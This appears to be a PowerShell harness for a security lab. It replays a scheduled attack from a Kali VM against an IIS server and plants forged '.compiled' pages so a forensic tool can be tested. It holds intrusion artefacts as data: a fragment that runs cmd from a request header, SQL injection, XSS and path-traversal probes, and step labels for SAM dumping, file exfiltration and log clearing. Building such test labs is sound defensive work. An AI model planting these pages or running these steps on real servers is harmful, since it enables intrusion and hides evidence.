# Runs the fixed lab attack from Kali at offsets from T0, and plants the
# matching .compiled pages on WEB01 just before each request. Run from a host
# shell (VMware guest operations and SMB must be reachable):
#   powershell -ExecutionPolicy Bypass -File G:\Vms\NemesIIs_Lab\Build\Invoke-LabRun.ps1
#   ... -WhatIf   prints the schedule and changes nothing
# Nothing here is a working exploit: each URL only selects one of the fixed
# steps in Lab.aspx, and the planted XML carries text that the tool can find.
param([switch]$WhatIf, [string]$Kali)
$ErrorActionPreference = 'Stop'

$cfg = Import-PowerShellDataFile (Join-Path $PSScriptRoot 'Lab.config.psd1')
$lab = Split-Path $PSScriptRoot -Parent
$vmrun = 'H:\VMware\vmrun.exe'
$web = $cfg.Machines.WEB01.IP
$log = Join-Path $lab 'Logs\run-log.txt'
$tail = '/.../.../.../.../.../.../.../.../Windows/WinSxS/amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f/default.aspx'
$compiledRel = 'Windows\Microsoft.NET\Framework64\v4.0.30319\Temporary ASP.NET Files\root\cd1\ef6'
$dest = "\\$web\C$\$($compiledRel -replace '/', '\')"
$plantDir = Join-Path $PSScriptRoot '.plant'
$guest = @('-T', 'ws', '-gu', $cfg.KaliUser, '-gp', $cfg.KaliPassword)

New-Item (Split-Path $log) -ItemType Directory -Force | Out-Null
New-Item $plantDir -ItemType Directory -Force | Out-Null
function Say($m) {
    $line = "$(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')  $m"
    Write-Host $line
    if (-not $WhatIf) { Add-Content -LiteralPath $log -Value $line }
}
function Invoke-VmRun {
    param([string[]]$VmArgs, [switch]$IgnoreError)
    $prev = $ErrorActionPreference
    $ErrorActionPreference = 'Continue'
    $out = @(& $vmrun @VmArgs 2>&1)
    $code = $LASTEXITCODE
    $ErrorActionPreference = $prev
    if ($code -ne 0 -and -not $IgnoreError) { throw "vmrun $($VmArgs -join ' ') failed (exit $code): $($out -join ' ')" }
    $out
}
function Invoke-Net {
    param([string[]]$NetArgs, [switch]$IgnoreError)
    $prev = $ErrorActionPreference
    $ErrorActionPreference = 'Continue'
    $out = @(& net.exe @NetArgs 2>&1)
    $code = $LASTEXITCODE
    $ErrorActionPreference = $prev
    if ($code -ne 0 -and -not $IgnoreError) { throw "net $($NetArgs -join ' ') failed (exit $code): $($out -join ' ')" }
    $out
}

# Step schedule. who = A (Kali's own address) or B (10.0.0.101).
# The memory-shell step 19 is at 02:35; aaaa0009 (log clear) stays last at 03:10.
$schedule = @(
    [pscustomobject]@{ ID = 'aaaa0001'; At = '00:00'; Step = 1;  Who = 'A' }
    [pscustomobject]@{ ID = 'aaaa0002'; At = '00:03'; Step = 2;  Who = 'A' }
    [pscustomobject]@{ ID = 'aaaa0003'; At = '00:10'; Step = 3;  Who = 'A' }
    [pscustomobject]@{ ID = 'aaaa0004'; At = '00:15'; Step = 4;  Who = 'A' }
    [pscustomobject]@{ ID = 'aaaa0005'; At = '00:25'; Step = 5;  Who = 'A' }
    [pscustomobject]@{ ID = 'aaaa0006'; At = '00:40'; Step = 6;  Who = 'A' }
    [pscustomobject]@{ ID = 'aaaa0007'; At = '00:55'; Step = 7;  Who = 'A' }
    [pscustomobject]@{ ID = 'aaaa0008'; At = '01:05'; Step = 8;  Who = 'A' }
    [pscustomobject]@{ ID = 'aaaa0010'; At = '02:00'; Step = 14; Who = 'A' }
    [pscustomobject]@{ ID = 'aaaa0011'; At = '02:10'; Step = 15; Who = 'A' }
    [pscustomobject]@{ ID = 'aaaa0012'; At = '02:20'; Step = 16; Who = 'A' }
    [pscustomobject]@{ ID = 'aaaa0013'; At = '02:30'; Step = 17; Who = 'A' }
    [pscustomobject]@{ ID = 'aaaa0015'; At = '02:35'; Step = 19; Who = 'A' }
    [pscustomobject]@{ ID = 'aaaa0014'; At = '02:45'; Step = 18; Who = 'A' }
    [pscustomobject]@{ ID = 'aaaa0009'; At = '03:10'; Step = 9;  Who = 'A' }
    [pscustomobject]@{ ID = 'bbbb0001'; At = '10:00'; Step = 10; Who = 'B' }
    [pscustomobject]@{ ID = 'bbbb0002'; At = '10:03'; Step = 11; Who = 'B' }
    [pscustomobject]@{ ID = 'bbbb0003'; At = '10:10'; Step = 12; Who = 'B' }
    [pscustomobject]@{ ID = 'bbbb0004'; At = '10:40'; Step = 13; Who = 'B' }
)
$noise = @(
    @{ At = '00:20'; Path = '/../../windows/win.ini' }
    @{ At = '00:50'; Path = "/?id=1%27+OR+1%3D1--" }
    @{ At = '01:20'; Path = '/?q=%3Cscript%3Ealert(1)%3C/script%3E' }
    @{ At = '01:50'; Path = '/?file=php://filter/resource=index.php' }
    @{ At = '02:12'; Path = '/?cmd=%3Bcat%20/etc/passwd' }
    @{ At = '02:22'; Path = '/cmd.aspx' }
    @{ At = '02:32'; Path = '/wp-admin/' }
    @{ At = '02:40'; Path = '/.git/config' }
    @{ At = '02:50'; Path = '/shell.php' }
    @{ At = '03:00'; Path = '/1.asp' }
    @{ At = '03:20'; Path = '/up.aspx' }
    @{ At = '03:30'; Path = '/index.jsp' }
)
$memo = @{
    aaaa0001 = 'whoami'; aaaa0002 = 'read whoami'; aaaa0003 = 'curl payload';
    aaaa0004 = 'net localgroup Administrators'; aaaa0005 = 'net use FILE01';
    aaaa0006 = 'robocopy Finance'; aaaa0007 = 'curl -T Finance.zip';
    aaaa0008 = 'certutil urlcache'; aaaa0009 = 'wevtutil cl System';
    aaaa0010 = 'net user svc_help'; aaaa0011 = 'reg save HKLM\SAM';
    aaaa0012 = 'bitsadmin job1'; aaaa0013 = 'updates.aspx';
    aaaa0014 = 'netsh advfirewall';
    aaaa0015 = 'cHVibGljIHN0YXRpYyBjbGFzcyBOZW1lc0xhYk1lbW9yeVNoZWxsIHsKICAgIHB1YmxpYyBzdGF0aWMgcmVhZG9ubHkgc3RyaW5nIE1hcmtlciA9ICJORU1FU0lJUy1NRU1TSEVMTC1MQUItMjAyNi0xMTE1IjsKfQ==';
    bbbb0001 = 'whoami'; bbbb0002 = 'read whoami'; bbbb0003 = 'schtasks EdgeUpdate';
    bbbb0004 = 'read b.txt'
}

if ($WhatIf) {
    "  T0 = next whole UTC minute + 2 seconds"
    foreach ($r in $schedule) {
        "  $($r.ID)  $($r.At)  step $($r.Step)  $($r.Who)  $(if ($r.Step -eq 19) { 'memory shell' } else { '' })"
    }
    "  extra: bbbb0005  10:41  GET /updates.aspx?t=c2  B"
    "  $($noise.Count) fixed noise probes from the real Kali address (no steps)"
    "Would plant $($schedule.Count) .compiled pages, copy and run the Kali script, and write $log."
    return
}

# ---------- Kali: start, address, folders, payload, server ----------
Invoke-VmRun -VmArgs @('-T', 'ws', 'start', $cfg.KaliVmx, 'nogui') -IgnoreError | Out-Null
if (-not $Kali) {
    $deadline = (Get-Date).AddMinutes(3)
    do {
        $ipOut = @(Invoke-VmRun -VmArgs @('-T', 'ws', 'getGuestIPAddress', $cfg.KaliVmx) -IgnoreError)
        $joined = ($ipOut -join ' ')
        if ($joined -match '(?m)(?<!\d)(10\.0\.0\.\d+)(?!\d)') { $Kali = $Matches[1]; break }
        Start-Sleep 5
    } while ((Get-Date) -lt $deadline)
}
if (-not $Kali -or $Kali -notmatch '^10\.0\.0\.\d+$') { throw "Kali has no VMnet1 (10.0.0.x) address. Start it and check its network." }
if (-not (Test-Connection -ComputerName $Kali -Count 1 -Quiet -ErrorAction SilentlyContinue)) { throw "Kali $Kali does not answer." }
$kali = $Kali
Say "Kali = $kali, B = 10.0.0.101"

Invoke-VmRun -VmArgs ($guest + @('runProgramInGuest', $cfg.KaliVmx, '/usr/bin/pkill', '-f', '/home/kali/lab/serve.py')) -IgnoreError | Out-Null
Invoke-VmRun -VmArgs ($guest + @('runProgramInGuest', $cfg.KaliVmx, '/usr/bin/pkill', '-f', '/home/kali/lab/kali-attack.sh')) -IgnoreError | Out-Null
Invoke-VmRun -VmArgs ($guest + @('runProgramInGuest', $cfg.KaliVmx, '/bin/rm', '-rf', '/home/kali/lab')) -IgnoreError | Out-Null
foreach ($d in '/home/kali/lab', '/home/kali/lab/payloads', '/home/kali/lab/loot') {
    Invoke-VmRun -VmArgs ($guest + @('createDirectoryInGuest', $cfg.KaliVmx, $d)) -IgnoreError | Out-Null
}
$pay = Join-Path $PSScriptRoot 'Kali\payloads\payload.bin'
New-Item (Split-Path $pay) -ItemType Directory -Force | Out-Null
if (-not (Test-Path -LiteralPath $pay)) { [IO.File]::WriteAllText($pay, "NemesIIS lab payload - harmless text`n") }
Invoke-VmRun -VmArgs ($guest + @('copyFileFromHostToGuest', $cfg.KaliVmx, $pay, '/home/kali/lab/payloads/payload.bin')) | Out-Null
Invoke-VmRun -VmArgs ($guest + @('copyFileFromHostToGuest', $cfg.KaliVmx, (Join-Path $PSScriptRoot 'Kali\serve.py'), '/home/kali/lab/serve.py')) | Out-Null

# B's second address 10.0.0.101 must be added as root in Kali. The helper
# script exists only for the run and is removed from both sides afterwards.
$aliasGuest = '/home/kali/lab/set-b-alias.sh'
$aliasHost = Join-Path $plantDir 'set-b-alias.sh'
$aliasText = @"
#!/bin/bash
printf '%s\n' '$($cfg.KaliPassword)' | sudo -S -p '' /usr/sbin/ip addr add 10.0.0.101/24 dev eth0 2>/dev/null || true
/usr/sbin/ip -4 -o addr show dev eth0 > /home/kali/lab/b-alias.txt
"@
[IO.File]::WriteAllText($aliasHost, $aliasText.Replace("`r`n", "`n"))
Invoke-VmRun -VmArgs ($guest + @('copyFileFromHostToGuest', $cfg.KaliVmx, $aliasHost, $aliasGuest)) | Out-Null
Invoke-VmRun -VmArgs ($guest + @('runProgramInGuest', $cfg.KaliVmx, '/bin/bash', $aliasGuest)) | Out-Null
Invoke-VmRun -VmArgs ($guest + @('runProgramInGuest', $cfg.KaliVmx, '/bin/rm', '-f', $aliasGuest)) -IgnoreError | Out-Null
Remove-Item -LiteralPath $aliasHost -Force -ErrorAction SilentlyContinue
$aliasOut = Join-Path $lab 'Logs\kali-alias.txt'
Invoke-VmRun -VmArgs ($guest + @('copyFileFromGuestToHost', $cfg.KaliVmx, '/home/kali/lab/b-alias.txt', $aliasOut)) | Out-Null
if ((Get-Content -LiteralPath $aliasOut -Raw) -notmatch '10\.0\.0\.101/24') { throw 'Kali did not get 10.0.0.101 (see Logs\kali-alias.txt).' }
Say 'Kali eth0 has 10.0.0.101 as its second address'

# Start the tiny payload server without waiting for the server to exit.
Invoke-VmRun -VmArgs ($guest + @('runProgramInGuest', $cfg.KaliVmx, '-noWait', '/usr/bin/python3', '/home/kali/lab/serve.py')) | Out-Null
$served = $false
$deadline = (Get-Date).AddSeconds(30)
do {
    try {
        $resp = Invoke-WebRequest "http://${kali}:8000/payload.bin" -UseBasicParsing -TimeoutSec 5
        if ($resp.StatusCode -eq 200 -and [bool]$resp.Content) { $served = $true; break }
    } catch { }
    Start-Sleep 1
} while ((Get-Date) -lt $deadline)
if (-not $served) { throw "Kali's server did not answer on http://${kali}:8000/payload.bin" }
Say "Kali server answers on port 8000"

# ---------- WEB01: deploy Lab.aspx with the real Kali address, plant pages ----------
Invoke-Net -NetArgs @('use', "\\$web\C$", '/delete') -IgnoreError | Out-Null
Invoke-Net -NetArgs @('use', "\\$web\C$", $cfg.AdminPassword, '/user:Administrator') | Out-Null
$la = [IO.File]::ReadAllText((Join-Path $PSScriptRoot 'Setup\Lab.aspx'))
$la2 = [regex]::Replace($la, '(?<=\bstring kali = ")[0-9.]+(?=";)', $kali)
if ($la2 -notmatch [regex]::Escape("string kali = `"$kali`";")) { throw 'Could not set the Kali address in Lab.aspx.' }
$remotePage = "\\$web\C$\inetpub\wwwroot\Lab.aspx"
if (Test-Path -LiteralPath $remotePage) {
    try { [IO.File]::SetAttributes($remotePage, [IO.FileAttributes]::Normal) } catch { }
    Remove-Item -LiteralPath $remotePage -Force -ErrorAction SilentlyContinue
}
[IO.File]::WriteAllText($remotePage, $la2, (New-Object System.Text.UTF8Encoding($false)))
Copy-Item -LiteralPath $pay -Destination "\\$web\C$\Lab\payload.bin" -Force
Say 'Deployed Lab.aspx with the real Kali address'
$prevEap = $ErrorActionPreference; $ErrorActionPreference = 'Continue'
try { $warm = [string](Invoke-WebRequest "http://$web/Lab.aspx?step=0" -UseBasicParsing -TimeoutSec 30).Content } catch { $warm = "ERROR: $_" }
$ErrorActionPreference = $prevEap
if ($warm -notmatch 'STEP UNKNOWN') { throw "WEB01 did not answer STEP UNKNOWN on Lab.aspx: $warm" }
Say 'WEB01 answers Lab.aspx with the deployed page'
# Enable the Remote Service Management firewall group on WEB01 once (for the collection tasks).
$ment = [string](Invoke-WebRequest "http://$web/Lab.aspx?step=20" -UseBasicParsing -TimeoutSec 30).Content
if ($ment -notmatch 'OK 20') { throw "Could not enable remote management on WEB01: $ment" }
Say 'WEB01 maintenance step 20 ok'
[void][IO.Directory]::CreateDirectory($dest)
Get-ChildItem -LiteralPath $dest -Filter 'default.aspx.*.compiled' -ErrorAction SilentlyContinue | Remove-Item -Force -ErrorAction SilentlyContinue

# T0 is the next whole UTC minute + 2 s, with at least 15 s left to copy files.
$now = [datetime]::UtcNow
$t0 = [datetime]::SpecifyKind($now.AddMinutes(1).AddSeconds(-$now.Second).AddMilliseconds(-$now.Millisecond).AddSeconds(2), 'Utc')
if (($t0 - $now).TotalSeconds -lt 15) { $t0 = $t0.AddMinutes(1) }
Say "T0 = $($t0.ToString('yyyy-MM-dd HH:mm:ss')) UTC"
# Schedule offsets are written mm:ss (for example 00:03 = three seconds, 10:41 = ten minutes forty-one seconds).
function Offset([string]$Text) {
    $p = $Text -split ':'
    if ($p.Count -eq 2) { [timespan]::FromMinutes([int]$p[0]).Add([timespan]::FromSeconds([int]$p[1])) }
    else { [timespan]$Text }
}
function Stamps($row) { [datetime]::SpecifyKind($t0.Add((Offset $row.At)), 'Utc') }

# Prepare the exact XML that will be planted, so the background job only
# copies files and sets their UTC timestamps. The planted page carries the
# same fixed C/R fragments as the test helper, so the tool sees a COMMAND or
# FILE READ request and can tie the host command events to it.
$ls = [string][char]0x2028; $lq = [string][char]0x201c; $rq = [string][char]0x201d
$readRows = @{ aaaa0002 = 'oaaaa1.txt'; bbbb0002 = 'obbbb1.txt'; bbbb0004 = 'b.txt' }
function PageCode($id) {
    if ($readRows.ContainsKey($id)) {
        "Dim r=HttpContext.Current.Response${ls}On Error Resume Next${ls}r.BinaryWrite(System.IO.File.ReadAllBytes(System.IO.Path.GetTempPath()&${lq}$($readRows[$id])${rq}))${ls}r.End"
    } else {
        "Dim r=HttpContext.Current.Response${ls}System.Diagnostics.Process.Start(${lq}cmd${rq},HttpContext.Current.Request.Headers(${lq}X-C${rq}))${ls}r.Write(${lq}OK${rq})${ls}r.End"
    }
}
$items = @()
$n = 0
foreach ($r in $schedule) {
    $n++
    $idPart = "'$($r.ID)"
    $code = PageCode $r.ID
    if ($r.ID -eq 'aaaa0015') { $code = "$code${ls}Dim m=${lq}$($memo[$r.ID])${rq}" }
    $vp = [Security.SecurityElement]::Escape("/x${ls}Shared Sub New${ls}$code${ls}End Sub${ls}$idPart$tail")
    $src = Join-Path $plantDir ("default.aspx.{0:x8}.compiled" -f $n)
    [IO.File]::WriteAllText($src, "<?xml version=`"1.0`" encoding=`"utf-8`"?>`r`n<preserve resultType=`"3`" virtualPath=`"$vp`" hash=`"1`" assembly=`"App_Web_x`" />")
    $items += [pscustomobject]@{ ID = $r.ID; No = $n; Src = $src; At = (Stamps $r) }
}

# Render the Kali script with every hit in UTC time order (noise interleaved).
$hits = @()
foreach ($r in $schedule) {
    $ip = if ($r.Who -eq 'A') { $kali } else { '10.0.0.101' }
    $url = "http://$web/Lab.aspx?step=$($r.Step)&id='$($r.ID)$tail"
    $hits += [pscustomobject]@{ At = (Stamps $r); Line = "hit '$((Stamps $r).ToString('yyyy-MM-dd HH:mm:ss'))' '$ip' `"$url`"" }
}
foreach ($x in $noise) {
    $at = Stamps $x
    $url = "http://$web/$($x.Path)"
    $hits += [pscustomobject]@{ At = $at; Line = "hit '$($at.ToString('yyyy-MM-dd HH:mm:ss'))' '$kali' `"$url`"" }
}
$atExtra = $t0.Add((Offset '10:41'))
$urlExtra = "http://$web/updates.aspx?t=c2"
$hits += [pscustomobject]@{ At = $atExtra; Line = "hit '$($atExtra.ToString('yyyy-MM-dd HH:mm:ss'))' '10.0.0.101' `"$urlExtra`"" }
$lines = @($hits | Sort-Object At | ForEach-Object { $_.Line })
$template = [IO.File]::ReadAllText((Join-Path $PSScriptRoot 'Kali\kali-attack.sh.in'))
$script = $template.Replace('{{B_IP}}', '10.0.0.101').Replace('{{LINES}}', ($lines -join "`n"))
$sh = Join-Path $PSScriptRoot 'Kali\kali-attack.sh'
[IO.File]::WriteAllText($sh, $script.Replace("`r`n", "`n"))
Invoke-VmRun -VmArgs ($guest + @('copyFileFromHostToGuest', $cfg.KaliVmx, $sh, '/home/kali/lab/kali-attack.sh')) | Out-Null
Say "Copied kali-attack.sh with $($schedule.Count) steps, $($noise.Count) probes and one extra request"

$plant = Start-Job -ScriptBlock {
    param($rows, $to, $web, $pw)
    $prev = $ErrorActionPreference
    $ErrorActionPreference = 'Continue'
    $null = & net.exe use "\\$web\C$" $pw "/user:Administrator" 2>&1
    $ErrorActionPreference = 'Stop'
    foreach ($i in $rows) {
        $wait = ($i.At - [datetime]::UtcNow).TotalSeconds - 1
        if ($wait -gt 0) { Start-Sleep -Seconds $wait }
        $name = "default.aspx.{0:x8}.compiled" -f $i.No
        $path = Join-Path $to $name
        Copy-Item -LiteralPath $i.Src -Destination $path -Force
        [IO.File]::SetLastWriteTimeUtc($path, $i.At)
        Add-Content -LiteralPath 'G:\Vms\NemesIIs_Lab\Logs\run-log.txt' "planted $($i.ID) $($i.At.ToString('o'))"
    }
} -ArgumentList $items, $dest, $web, $cfg.AdminPassword
Start-Sleep 2
if ($plant.State -ne 'Running') { throw "Planted-page job did not start: $($plant.State)" }

try {
    Say 'Starting the attack script in Kali; waiting for the scheduled requests'
    Invoke-VmRun -VmArgs ($guest + @('runProgramInGuest', $cfg.KaliVmx, '/bin/bash', '/home/kali/lab/kali-attack.sh')) | Out-Null
    Say 'Attack script finished in Kali'
    $done = Wait-Job -Job $plant -Timeout 60
    if (-not $done) { throw "The planting job is still running." }
    if ($plant.State -ne 'Completed') {
        Receive-Job -Job $plant -ErrorAction SilentlyContinue | ForEach-Object { Say "plant: $_" }
        throw "The planting job ended as $($plant.State)."
    }
    Try { Receive-Job -Job $plant -ErrorAction Stop | Out-Null } Catch { throw "Planting job failed: $_" }
    Say 'Attack run finished'
} finally {
    if ($plant.State -eq 'Running') { Stop-Job -Job $plant }
    Remove-Job -Job $plant -Force -ErrorAction SilentlyContinue
    Invoke-Net -NetArgs @('use', "\\$web\C$", '/delete') -IgnoreError | Out-Null
}
